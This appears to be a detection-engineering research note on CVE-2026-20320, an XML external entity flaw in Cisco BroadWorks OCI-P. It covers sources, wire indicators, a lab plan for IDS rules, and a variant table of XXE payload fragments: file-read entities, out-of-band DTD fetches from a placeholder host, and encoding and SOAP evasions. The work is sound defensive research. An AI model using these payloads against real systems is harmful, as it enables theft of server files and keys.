# Research — CVE-2026-20320 (Cisco BroadWorks OCI XXE, "Operation Snowball")

Date: 2026-11-18. Step 2 (Gather context). Rule id 231 / broadworks_oci_xxe.

## 1. fetch_intel.py output and source status

Command: `python3 -I skill/mmt-rule-generator/scripts/fetch_intel.py CVE-2026-20320` (exit code appended by the wrapper as EXIT=).

```text
## CVE-2026-20320
Source: https://www.cve.org/CVERecord?id=CVE-2026-20320

**Description:** A vulnerability in the Open Client Interface (OCI) XML Parser of Cisco BroadWorks could allow an unauthenticated, remote attacker to read sensitive configuration information on an affected system. 

 This vulnerability exists because XML entries are improperly parsed due to external entity resolution being allowed by default. An attacker could exploit this vulnerability by sending a crafted XML message to the Open Client Interface &ndash; Provisioning (OCI-P) service. A successful exploit could allow the attacker to view sensitive files from the filesystem with the privileges of the Cisco BroadWorks user.

**Weakness:** Improper Restriction of XML External Entity Reference
**Affected:** Cisco Cisco BroadWorks
**Scores:** cvssV3_1 7.5 CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N

**References likely to hold a PoC, lab or pcap:**

**Other references:**
- https://sec.cloudapps.cisco.com/security/center/content/CiscoSecurityAdvisory/cisco-sa-bworks-xxe-uwUd7CEt
EXIT=0
```

### Source status

| Source | URL / path | Status | What it gave |
|---|---|---|---|
| CVE record (cve.org API) | https://cveawg.mitre.org/api/cve/CVE-2026-20320 (via fetch_intel.py; also curl'd) | reachable | Description, CWE-611, CVSS 7.5, CNA ref = Cisco advisory; CISA-ADP container: KEV dateAdded 2026-11-10, SSVC Exploitation=active, third-party ref to Malbear report |
| Cisco advisory cisco-sa-bworks-xxe-uwUd7CEt | https://sec.cloudapps.cisco.com/security/center/content/CiscoSecurityAdvisory/cisco-sa-bworks-xxe-uwUd7CEt | reachable (curl, HTML 233 KB) | Title "Cisco BroadWorks **Out-of-Band Blind** XML External Entity Injection Vulnerability"; affected ADP/AS/PS/XSP < RI.2026.07; ADP footnote 1 = "Open Client Server (OCS) and OCIOverSoap"; bug CSCwv48590; v1.0 2026-08-19, v1.1 2026-11-12 "known active exploitation", **v1.2 2026-11-13 "Cisco does not have direct evidence of active exploitation"**; no payload, no PoC |
| CISA KEV JSON feed | https://www.cisa.gov/sites/default/files/feeds/known_exploited_vulnerabilities.json (catalog 2026.11.17) | reachable | CVE-2026-20320 dateAdded **2026-11-10** (verified, no longer only user-stated), dueDate 2026-11-24, CWE-611, ransomware=Unknown |
| Malbear Labs "Operation Snowball" (Nov 8, 2026) | https://malbearlabs.com/posts/operation-snowball-inside-an-autonomous-ai-intrusion-campaign | reachable (200) | XSP Release 23.0.1.1075 "running on port 2208"; "A crafted OCI request to port 2208 causes the XML parser to read arbitrary files ... no prior authentication required"; loot = private keys/SSL creds. **No payload, no DOCTYPE text, no OOB callback host**; IoCs are Sliver C2/staging only. CVE-2026-20320 is not in the report's own CVE arsenal table (checked lines of the table; also noted by ThreatFrontier) |
| Press/secondary | bleepingcomputer.com/news/security/cisa-flags-cisco-broadworks-flaw-as-actively-exploited-in-attacks/ ; threatfrontier.com/articles/cisco-broadworks-cve-2026-20320-xxe-ai-agent-telco-intrusion ; securityonline.info/cve-2026-20320-cisco-broadworks-xxe ; ionix.io/threat-center/cve-2026-20320 ; penligent.ai/hackinglabs/es/cve-2026-20320/ | reachable (tinyfish fetch) | Only restate Cisco/Malbear; securityonline: "neither Cisco nor CISA confirms any public exploit code yet" |
| PoC search | tinyfish web search "CVE-2026-20320 ... exploit/poc/nuclei"; GitHub repo search API `q=CVE-2026-20320`, `broadworks+xxe` | reachable, **0 hits** | ismalicious.com search snippet (not fetched): "PoC-in-GitHub no public repository identified read 2026-11-11". **GitHub code search NOT performed** (`gh` disabled by harness; unauthenticated code-search API returned 401) |
| OCI-P spec (BroadWorks AS Provisioning Interface Spec R21.0, doc 05-BD5114-00, ©2014 BroadSoft) | http://www.sandelman.ca/tmp/broadworks/BW-ASProvisioningInterfaceSpec-R210.pdf (third-party mirror; sha256 1708c0ba68528b915609e73a6f19f7c8674e572313be997398c9342754fb09aa) | reachable | TCP framing, SOAP WSDL (processMessage + processOCIMessage), SOAP wire trace, OCS ports 2208/2209, AS OCI ports 2220/2320, login flow. Old release (R21) — current-release behaviour not verified |
| Cisco DevNet BroadWorks FAQ / Getting Started | https://developer.cisco.com/docs/broadworks/faqs/ , https://developer.cisco.com/docs/broadworks/getting-started/ | reachable | multiple OCI commands per SOAP message / per TCP document; OCI-P SOAP uses no SOAP headers |
| broadworks_ocip (Python) | https://github.com/broadworks-ocip/broadworks_ocip (moved from nigelm/broadworks_ocip, whose README now only points to the org) — files `broadworks_ocip/api.py`, `base.py`, `tests/test_basic_command_xml.py` read as text via raw.githubusercontent.com | reachable | default port 2208; `socket.sendall(xml + b"\n")`; reads until `</BroadsoftDocument>`; ISO-8859-1 XML declaration; AuthenticationRequest → LoginRequest14sp4 |
| cwmiller/broadworks-connector (PHP) | https://github.com/cwmiller/broadworks-connector (`src/Ocip/SoapTransport.php`, `TcpTransport.php`) | reachable | `$client->processOCIMessage(['in0' => $request])`, WSDL URL `.../webservice/services/ProvisioningService?wsdl`; TCP reader waits for `</BroadsoftDocument>\n` |
| Jordan-Prescott/broadworks-ocip-soap, lukebeer/broadworks-ocip | github.com/Jordan-Prescott/broadworks-ocip-soap (`src/broadworks_ocip_soap/api.py`), github.com/lukebeer/broadworks-ocip (`.../Transport/SOAPTransport.php`) | reachable | zeep `service.processOCIMessage(xml)` (string argument → escaped by SOAP stack); lukebeer sets `SOAPAction: ""` |
| cwmoss/oci-p | https://github.com/cwmoss/oci-p | **404 not found** | — |
| Cisco R25 upgrade MOP (`OCIOverSoap ... context path /webservice`) | cisco.com/c/en/us/support/docs/unified-communications/broadworks-application-server/220570-broadworks-servers-r25-upgrade-mop.html | **search snippet only (not fetched)** | ADP/XSP OCIOverSoap context path `/webservice` |
| XXE references | https://portswigger.net/web-security/xxe , https://portswigger.net/web-security/xxe/blind , https://owasp.org/www-community/vulnerabilities/XML_External_Entity_(XXE)_Processing , https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/XXE%20Injection/README.md , https://www.w3.org/TR/xml/ | reachable | variant inventory (section 4) |
| Public pcaps | https://wiki.wireshark.org/SampleCaptures ; https://www.netresec.com/?page=PcapFiles ; GitHub repo search `broadworks+pcap`, `ocip+pcap`; tinyfish search `"BroadsoftDocument" pcap` | reachable, **0 relevant hits** | no OCI-P or CVE-2026-20320 pcap found |
| Reddit r/VOIP "broadworks NS provisioning via OSS" | reddit.com/r/VOIP/comments/1jdmrrh/... | **blocked** (bot challenge) | — |

## 2. Attack summary

CVE-2026-20320 is an unauthenticated XXE (CWE-611) in the OCI XML parser of Cisco BroadWorks ADP (OCS and OCIOverSoap), AS, PS and XSP before RI.2026.07: "external entity resolution being allowed by default", and an attacker sends "a crafted XML message to the Open Client Interface – Provisioning (OCI-P) service" to read files with the BroadWorks user's privileges [Cisco advisory; CVE record]. Cisco's advisory title calls it an "Out-of-Band Blind" XXE, so the attacker most likely gets file contents back through an external DTD/parameter-entity callback rather than in the OCI response [Cisco advisory title; OOB mechanics: PortSwigger blind XXE]. Malbear Labs reports it as the initial access in "Operation Snowball": a crafted OCI request to an XSP (R23.0.1.1075) on TCP 2208, with no authentication, recovered the system identity private key and SSL credentials [Malbear]. CISA added it to KEV on 2026-11-10 (due 2026-11-24) [KEV feed]; Cisco's advisory v1.2 (2026-11-13) says Cisco itself has no direct evidence of active exploitation [Cisco advisory revision history]. **No public payload, PoC or pcap exists** in any source reached. The DOCTYPE/ENTITY indicators below are therefore *inferred from CWE-611 and generic XXE technique*, not observed for this CVE.

## 3. Indicator table

"order/window": the brief fixes threshold = single matching message, no rate/window.

| # | protocol/port | message | field | value/pattern | order | window | direction | source |
|---|---|---|---|---|---|---|---|---|
| I1 | TCP, dst port 2208 (OCS cleartext client port; overridable — also AS OCI 2220 / OCI-C 2221 seen in spec) | any OCI-P document (no auth needed: XXE fires at parse time, before AuthenticationRequest/Login; do NOT require `BroadsoftDocument` root or a specific command) | TCP payload (raw XML, no framing header; doc ends with `</BroadsoftDocument>` + `\n`) | `<!DOCTYPE` (ASCII/UTF-8/ISO-8859-1, case-sensitive) anywhere in payload, typically after `<?xml ...?>` and before the root element | single packet/message | none | client → server | port: Malbear; framing: spec §3.2 ("standard TCP/IP connection with no special headers"), broadworks_ocip api.py (`sendall(xml + b"\n")`), cwmiller TcpTransport.php; DOCTYPE: **inferred** (CWE-611, PortSwigger/OWASP) — **unverified for this CVE** |
| I2 | TCP dst 2208 | same | TCP payload | UTF-16LE `3C 00 21 00 44 00 4F 00 43 00 54 00 59 00 50 00 45 00` / UTF-16BE `00 3C 00 21 00 44 00 4F 00 43 00 54 00 59 00 50 00 45`, with or without BOM (`FF FE` / `FE FF`) | single | none | c→s | PayloadsAllTheThings "Bypass via Character Encoding"; XML 1.0 §2.2 ("All XML processors MUST accept the UTF-8 and UTF-16 encodings") and Appendix F — whether BroadWorks' parser accepts UTF-16 on 2208 is **unverified** |
| I3 | TCP dst 2208 | same | TCP payload | inside the DTD: `<!ENTITY` + optional `%` + name + `SYSTEM "uri"` or `PUBLIC "pubid" "uri"`; and/or external subset `<!DOCTYPE x SYSTEM "http://..."`; param-entity reference `%name;` | single | none | c→s | PortSwigger blind XXE; PATT ("SYSTEM and PUBLIC are almost synonym"); **inferred** (secondary indicator only — the brief triggers on DOCTYPE alone) |
| I4 | HTTP (any port; XSP/ADP web container, usually 80/443, HTTPS not visible) | POST `/webservice/services/ProvisioningService` (SOAP 1.1, `Content-Type: text/xml`, `SOAPAction: ""`) | HTTP body, SOAP Body child `processOCIMessage` (or **`processMessage`**), one string argument (`request`/`in0`/`arg0` depending on client) | operation name `processOCIMessage`, then inner OCI XML containing `!DOCTYPE`, appearing as `&lt;!DOCTYPE` (entity-escaped, as in the spec trace) or `<![CDATA[<!DOCTYPE` | op name precedes `!DOCTYPE` in body | none | c→s | spec §9.1 (WSDL with processMessage + processOCIMessage, `/webservice/services/ProvisioningService?wsdl`) and §9.3 (wire trace with `&lt;?xml ... &lt;BroadsoftDocument`); cwmiller SoapTransport.php (`in0`); Cisco advisory footnote (OCIOverSoap affected); DOCTYPE form: **inferred** |
| I5 | TCP 2209 / HTTPS | OCI-P over TLS / SOAP over HTTPS | — | not visible without decryption | — | — | — | spec §12.3.1 (`secureClientPort = 2209`), §9.4 Secure SOAP |

Background facts (cited):
- OCI-P message shape: `<?xml version="1.0" encoding="ISO-8859-1"?>` + `<BroadsoftDocument protocol="OCI" xmlns="C" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"><sessionId xmlns="">…</sessionId><command xsi:type="AuthenticationRequest" xmlns=""><userId>…</userId></command></BroadsoftDocument>` [broadworks_ocip tests/test_basic_command_xml.py; spec §8].
- Login flow: AuthenticationRequest → AuthenticationResponse(nonce) → LoginRequest14sp4 (password = md5(nonce + ":" + sha1(pw))) [spec §11, §11.1; broadworks_ocip api.py].
- OCS ports: `clientPort = 2208`, `secureClientPort = 2209`; XSP→AS `asOCIPort=2220`, `asOCISecurePort=2320`, `asOCICPort=2221` [spec §12.3.1]. The SOAP servlet itself is an OCS client to `OCSAddress localhost / OCSPort 2208` [spec §9.1] — the SOAP-unwrapped XML is re-sent over 2208, normally on loopback (not on the wire).
- "The OCI-P uses an XML schema instead of a Document Type Definition (DTD)" [spec §3, R21] — supports, but does not prove, the brief's ASSUMED "legitimate OCI-P never carries a DTD".
- Multiple commands per SOAP message / per TCP document are allowed [DevNet FAQ].

## 4. Variant table

Attack variants (A#) are numbered so lab alerts can be mapped back.

| # | Variant | How it looks on the wire | Caught by "`<!DOCTYPE` on 2208 (ASCII+UTF-16)" + SOAP "`processOCIMessage` … `!DOCTYPE`"? | Source |
|---|---|---|---|---|
| A1 | Classic external general entity, SYSTEM | `<?xml ...?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><BroadsoftDocument ...>&xxe;...` | yes | OWASP XXE page; PortSwigger XXE |
| A2 | External general entity, PUBLIC | `<!ENTITY xxe PUBLIC "any" "http://h/x">` | yes | PATT §Classic XXE |
| A3 | OOB parameter entity (the "blind OOB" form) | `<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://h/evil.dtd"> %xxe;]>`; evil.dtd holds `%file;`/`%eval;`/`%exfiltrate;` (served from attacker, not in the request) | yes (DTD content fetched back is server→attacker, out of scope) | PortSwigger blind XXE; PATT §Out of Band XXE |
| A4 | External DTD subset only, no internal subset | `<!DOCTYPE BroadsoftDocument SYSTEM "http://h/x.dtd">` — no `<!ENTITY` in the request | yes (shows why "DOCTYPE + ENTITY" would be too narrow) | PATT §Out of Band XXE (Yunusov); XML 1.0 [28] `doctypedecl ::= '<!DOCTYPE' S Name (S ExternalID)? ...` |
| A5 | Error-based via local DTD repurposing | `<!DOCTYPE x [<!ENTITY % local_dtd SYSTEM "file:///usr/share/...dtd"> <!ENTITY % custom '...&#x25;...'> %local_dtd;]>` | yes | PortSwigger blind XXE "repurposing a local DTD" |
| A6 | Character references inside the DTD (`&#x25;` for `%`, keywords built inside entity values so `SYSTEM` never appears literally at top level) | no literal `SYSTEM`/`PUBLIC` anywhere: `<!DOCTYPE x [<!ENTITY % a "<!ENTITY &#x25; b &#x53;YSTEM 'http://h/'>"> %a; %b;]>` (char refs inside a parameter-entity value are expanded when `%a;` is referenced between declarations; lab must confirm a parser accepts it) | yes, because `<!DOCTYPE` itself must stay literal; a "DOCTYPE + SYSTEM" rule could be evaded — the reason the brief triggers on DOCTYPE alone | PortSwigger/PATT nested-entity payloads; XML 1.0 (char refs are not recognised in markup keywords; production [28] is the literal `'<!DOCTYPE'`) |
| A7 | Case/whitespace changes | `<!doctype`, `<!DocType` are **not** well-formed (XML 1.0 §1.2 "No case folding is performed"; [28] literal `'<!DOCTYPE'`), so a conforming parser rejects them and they cannot exploit. Whitespace: `S` after `<!DOCTYPE` can be space/TAB/CR/LF in any amount; no whitespace allowed inside `<!DOCTYPE` | yes (literal `<!DOCTYPE` unchanged); case variants are harmless to a conforming parser (lab can confirm Xerces rejects them) | W3C XML 1.0 §1.2, [3] S, [28] |
| A8 | DOCTYPE preceded by long prolog (comments/PIs/whitespace) or second document in the same TCP stream | `<?xml?><!-- 2000 bytes --><!DOCTYPE ...` → DOCTYPE in 2nd/3rd TCP segment | per-packet scan still sees it if `<!DOCTYPE` isn't split; see A9 | XML 1.0 [22] prolog `XMLDecl? Misc* (doctypedecl Misc*)?`; DevNet FAQ (multiple commands) |
| A9 | `<!DOCTYPE` split across TCP segments (small-MSS / deliberate segmentation) or IP fragments | `...<!DOC` \| `TYPE foo [...` | **not by a per-packet `tcp.p_payload` scan**; needs reassembly (`tcp.tcp_session_payload_up`, as in rule 67) or a cross-packet carry | generic IDS evasion; repo rule 67 pattern |
| A10 | UTF-16LE with BOM | `FF FE 3C 00 3F 00 78 00 ...` then `3C 00 21 00 44 00 4F 00 ...` | yes if the UTF-16 path is length-aware (NULs every other byte break `strstr`) | PATT table (BOM `FF FE`, example `FF FE 3C 00 3F 00 78 00 6D 00 6C 00`) |
| A11 | UTF-16BE with BOM | `FE FF 00 3C 00 3F 00 78 ...` | yes (same caveat) | PATT table (`FE FF 00 3C 00 3F 00 78 00 6D 00 6C`) |
| A12 | UTF-16LE / BE without BOM | starts `3C 00 3F 00` (LE) / `00 3C 00 3F` (BE) | yes (same caveat) | PATT "Reading first symbols of document"; XML 1.0 Appendix F |
| A13 | UCS-4 / UTF-32, EBCDIC (e.g. IBM037), UTF-7 | `<` = `00 00 00 3C` etc.; EBCDIC `4C 6F A7 94` = `<?xm` | **no** (outside "ASCII or UTF-16"); whether BroadWorks' Java parser accepts these is unknown | XML 1.0 Appendix F (lists UCS-4 byte orders and EBCDIC; notes UTF-7 may fail detection) |
| A14 | SOAP, entity-escaped inner document (normal client behaviour) | `<processOCIMessage><in0>&lt;?xml ...?&gt;&lt;!DOCTYPE foo [&lt;!ENTITY % x SYSTEM &quot;http://h/&quot;&gt; %x;]&gt;&lt;BroadsoftDocument ...` | yes (`!DOCTYPE` literal follows `&lt;`) | spec §9.3 wire trace; cwmiller SoapTransport.php; zeep (Jordan-Prescott) |
| A15 | SOAP, CDATA-wrapped inner document | `<in0><![CDATA[<?xml ...?><!DOCTYPE foo [...]>...]]></in0>` | yes | PATT §XXE Inside SOAP |
| A16 | SOAP, inner `!DOCTYPE` written with char refs in the envelope | `&lt;&#x21;&#x44;OCTYPE` or `&#60;&#33;DOC&#84;YPE` (outer parser decodes before passing the string to OCS) | **no** — literal `!DOCTYPE` absent on the wire | XML 1.0 char refs in content (§4.1); inference from the spec's string-argument design — lab must confirm Axis decodes them |
| A17 | SOAP, `!DOCTYPE` split across adjacent CDATA sections | `<![CDATA[<!DOC]]><![CDATA[TYPE ...]]>` | **no** | XML 1.0 §2.7 (CDATA); inference — lab must confirm |
| A18 | SOAP operation `processMessage` instead of `processOCIMessage` | `<processMessage><...>&lt;!DOCTYPE ...` | **no** if the branch keys only on `processOCIMessage` | spec §9.1 WSDL ("Two method names ... processMessage and processOCIMessage") |
| A19 | SOAP envelope in UTF-16, gzip `Content-Encoding`, `Transfer-Encoding: chunked`, HTTPS | — | no (UTF-16/gzip/TLS); chunked only if split across chunk boundaries | PATT encoding bypass; generic HTTP |
| A20 | DOCTYPE in the outer SOAP envelope itself | `<?xml?><!DOCTYPE soapenv:Envelope [...]><soapenv:Envelope>` | not by the `processOCIMessage … !DOCTYPE` order constraint (DOCTYPE comes before op name); targets Axis, not necessarily this CVE | inference; out of scope but listed |
| A21 | XInclude (no DOCTYPE) | `<x xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></x>` | no — **out of scope** (not a DOCTYPE; whether OCI parser is XInclude-aware is unknown) | PortSwigger "XInclude attacks"; PATT §XInclude |

## 5. Not detectable on the wire

- TLS transports: OCI-P on 2209 and SOAP over HTTPS (spec §12.3.1, §9.4).
- File read on the server and contents of the files read (system identity private key, SSL credentials) — host-side [Malbear].
- The OOB callback / DTD fetch from the BroadWorks host to the attacker, and C2 (Sliver `api.tablacysexplorer[.]com`, `146.70.53[.]182:2299`, etc.) — on the wire, but **out of scope** per brief; Malbear gives no XXE callback host.
- SOAP→OCS hop: the ProvisioningService servlet re-sends the unwrapped XML to OCS on `localhost:2208` [spec §9.1] — on loopback, not seen by a network probe.
- Whether parsing/entity resolution actually happened (vulnerable vs patched RI.2026.07) — the rule detects the attempt only.
- Parser identity and options inside BroadWorks (Xerces? which encodings?) — not public.

## 6. Repo findings (`work/mmt-security`, a78a4fd, read-only)

- `grep -il -E 'xxe|doctype|entity|broadworks|oci|xml' rules/*.xml` → 20 files, all false hits on substrings (`association`, `proto_hierachy`, EICAR, HTTP rules); `grep -i 'xxe|doctype|<!ENTITY|broadworks|ocip|2208' rules/*.xml` → **no rule mentions XXE, DOCTYPE, BroadWorks or OCI**.
- Useful payload-scan patterns:
  - `rules/54.EICARvirusTCP.xml` — `#em_check_eicar_virus(tcp.p_payload)`, char loop + `strstr` on a NUL-terminated string. Fine for ASCII `<!DOCTYPE`, **useless for UTF-16** (a NUL every other byte stops `strstr` and `while(*c)`).
  - `rules/67.EICARvirus_TCP_Reconstruct.xml` — same scan on `tcp.tcp_session_payload_up` (reassembled upstream TCP data): the pattern for A9 (split DOCTYPE).
  - `rules/77.log4shell_attack.xml` — multi-signature `strstr` over a decoded/normalised copy of `http.uri`/`http.user_agent`; a model for normalising before matching (e.g. decoding `&lt;`/char refs in the SOAP branch, A16).
  - `rules/13.datainSYN.xml` uses `tcp.payload_len`; `rules/98.http2_payload_fuzzing.xml` passes `(length, pointer)` to an embedded function and loops by length → the pattern for a length-aware UTF-16 `memmem`-style scan.
  - `rules/96.http2_dos_recognition.xml` reads `getenv("MMT_SEC_5G_DOS_HTTP2_MS_LIMIT")` → the pattern for the brief's env-var-overridable port.
  - Port checks use `tcp.dest_port` (e.g. `rules/1.ssh.xml`).
- Repo pcaps (`check/pcap`, `test/pcap`): **none contains OCI-P** (`grep -a 'processOCIMessage|BroadsoftDocument'` → 0 in all).
  `<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML ..."` appears (presumably in HTTP responses; direction not verified — no tshark on host) in `check/pcap/12.uri_invalid.pcap` (3), `15.nikto.pcap` (193), `30.31.nfs_upload.pcap` (3), `34.35.36.user_agent.pcap` (3), `test/pcap/nfs_upload.pcap` (3). These are good negative controls for the any-port SOAP branch (DOCTYPE without `processOCIMessage`) and show why an unconditioned "DOCTYPE anywhere, any port" rule would false-positive. They prove **nothing** about OCI-P false positives (different protocol). `http_1flow_p30.pcap` is a generic HTTP baseline for the SOAP branch.
- Brief notes 19.SQLI already failing in baseline (rule 13) — unrelated.

## 7. Evidence plan

1. **Repo**: no OCI-P / XXE pcap (section 6) → none.
2. **Public**: no pcap found — Wireshark SampleCaptures and NETRESEC lists have no BroadWorks/OCI/XXE entries; GitHub repo search (`CVE-2026-20320`, `broadworks xxe`, `broadworks pcap`, `ocip pcap`) 0 hits; web search found only forum posts that mention pcaps without publishing them. GitHub *code* search not run (gh disabled, API 401). No PoC to replay.
3. **cyberlab (chosen)**: a mock lab, no Cisco software (not available) and no real exploitation required — detection is on the client request bytes.
   - Server A: mock OCI-P listener on TCP **2208** (plain socket; reads until `</BroadsoftDocument>`, replies with a canned `AuthenticationResponse`/`ErrorResponse` per spec §8.1.3). Optionally a Java/Xerces parser with external entities enabled so A13/A16/A17 acceptance can be tested; it must not reach the internet.
   - Server B: HTTP SOAP endpoint `POST /webservice/services/ProvisioningService` accepting `processOCIMessage` and `processMessage` (Axis-like; returns `processOCIMessageReturn`).
   - Optional: dummy HTTP "attacker DTD" server inside the lab network so A3 produces a realistic (out-of-scope) callback.
   - Client: Python stdlib sender (framing as broadworks_ocip: XML + `\n`, ISO-8859-1 declaration).
   - **attack.pcap** must contain, each as a separate TCP connection (or one per numbered message): A1, A2, A3, A4, A5, A6, A8 (long prolog + 2nd document in same stream), A9 (DOCTYPE split across 2 segments, small writes / TCP_NODELAY), A10, A11, A12-LE, A12-BE on 2208; A14, A15 to SOAP `processOCIMessage`; A18 (`processMessage`) and A16/A17 as **known-miss** probes (to document coverage, not to pass); one A1 sent to a non-default port (e.g. 2220) to test the env-var override; known-miss / must-not-alert probes: A13 (one UCS-4 and one EBCDIC/IBM037 document — also answers open question 4) and A7 (lowercase `<!doctype`, must not exploit a conforming parser; documents rule behaviour). Label each with a distinct `sessionId` (e.g. `A10-utf16le-bom`) so alerts map to variants.
   - **benign.pcap** (same protocol, no attack) must contain: B1 AuthenticationRequest → AuthenticationResponse → LoginRequest14sp4 → LoginResponse on 2208; B2 several provisioning requests (UserGetRequest18, GroupGetListInServiceProviderRequest, GroupAddRequest from spec §8) incl. multi-command documents; B3 an OCI request whose *data* contains the text `DOCTYPE`/`ENTITY`/`SYSTEM` (e.g. groupName "DOCTYPE SYSTEM test") and an escaped `&lt;!DOCTYPE&gt;` inside an element value on 2208; B4 the same benign set over SOAP (`processOCIMessage`, entity-escaped as in spec §9.3) plus a SOAP response from server to client; B5 an ISO-8859-1 / UTF-8 / UTF-16 benign OCI request without DTD (encoding alone must not alert); B6 a plain HTML page with `<!DOCTYPE html>` served over HTTP on the lab (server→client, no `processOCIMessage`). B4b: a benign SOAP request whose OCI data value contains an escaped `&lt;!DOCTYPE` (on the wire `&amp;lt;!DOCTYPE`, since the inner XML is escaped again by the SOAP stack) — this WILL contain `!DOCTYPE` after `processOCIMessage` and is the main expected false-positive case for the SOAP branch.
   - Add repo negatives `check/pcap/15.nikto.pcap`, `12.uri_invalid.pcap`, `http_1flow_p30.pcap` for the SOAP branch.
4. **None**: not needed if the lab is built; without it the rule stays UNTESTED.

## 8. Open questions / unverified items

1. **No public payload**: the exact XXE request used in Operation Snowball (general vs parameter entity, external DTD, encoding, which OCI command) is unknown; all DOCTYPE/ENTITY indicators are inferred from CWE-611 + the "Out-of-Band Blind" title — `unverified`.
2. "Legitimate OCI-P never carries a DTD" stays **ASSUMED** (user) — supported only by spec R21 "XML schema instead of a DTD" and by all examples/libraries building documents without DOCTYPE. Legacy OSS/NS protocols (`com.broadsoft.protocols.nsoss.BroadsoftDocument`) were not checked (reddit blocked) — they use different services/ports, but a mixed-port deployment could be checked in the field.
3. Exploitation status conflict: KEV (2026-11-10, SSVC Exploitation=active) and Malbear say exploited; Cisco advisory v1.2 says no direct evidence. Malbear's report omits the CVE from its own arsenal table.
4. Which encodings BroadWorks' OCI parser accepts (UTF-16 with/without BOM, UCS-4, EBCDIC) — unknown. If UCS-4/EBCDIC are accepted, the "ASCII or UTF-16" design misses A13.
5. SOAP branch gaps: `processMessage` (A18), char-ref'd `!DOCTYPE` in the envelope (A16), split CDATA (A17), UTF-16/gzip envelopes (A19). Decide: add `processMessage` to the SOAP branch (cheap) and decide whether to decode `&lt;`/`&#..;` before matching (log4shell-style normalisation) or document as known misses. Conversely, a benign data value containing the text `<!DOCTYPE` becomes `&amp;lt;!DOCTYPE` on the SOAP wire and matches a plain `!DOCTYPE` search (expected FP, benign B4b); Matching `&lt;!DOCTYPE` / CDATA-context instead of bare `!DOCTYPE` would avoid that FP but is a **trade-off against the user's standing decision**, not a fix: it misses `&#60;!DOCTYPE` / `&#x3C;!DOCTYPE` (which bare `!DOCTYPE` catches) and still false-positives when a benign client CDATA-wraps a value containing `&lt;!DOCTYPE`.
6. Per-packet vs reassembled scanning (A9): `tcp.p_payload` misses a split `<!DOCTYPE`; `tcp.tcp_session_payload_up` (rule 67) — check its semantics/size limits in MMT-DPI v1.7.10 and whether it is NUL-terminated (UTF-16).
7. ADP OCIOverSoap path assumed to be `/webservice/services/ProvisioningService` (spec R21; R25 MOP snippet "context path /webservice", not fetched). The SOAP branch is path-independent anyway.
8. AS direct OCI ports 2220/2221 (spec §12.3.1) may also expose the parser; the env-var port override should allow a list or the operator must run several instances.
9. Spec is R21.0 (2014) from a third-party mirror; framing in current RI releases assumed unchanged (consistent with 2025-era open-source clients).
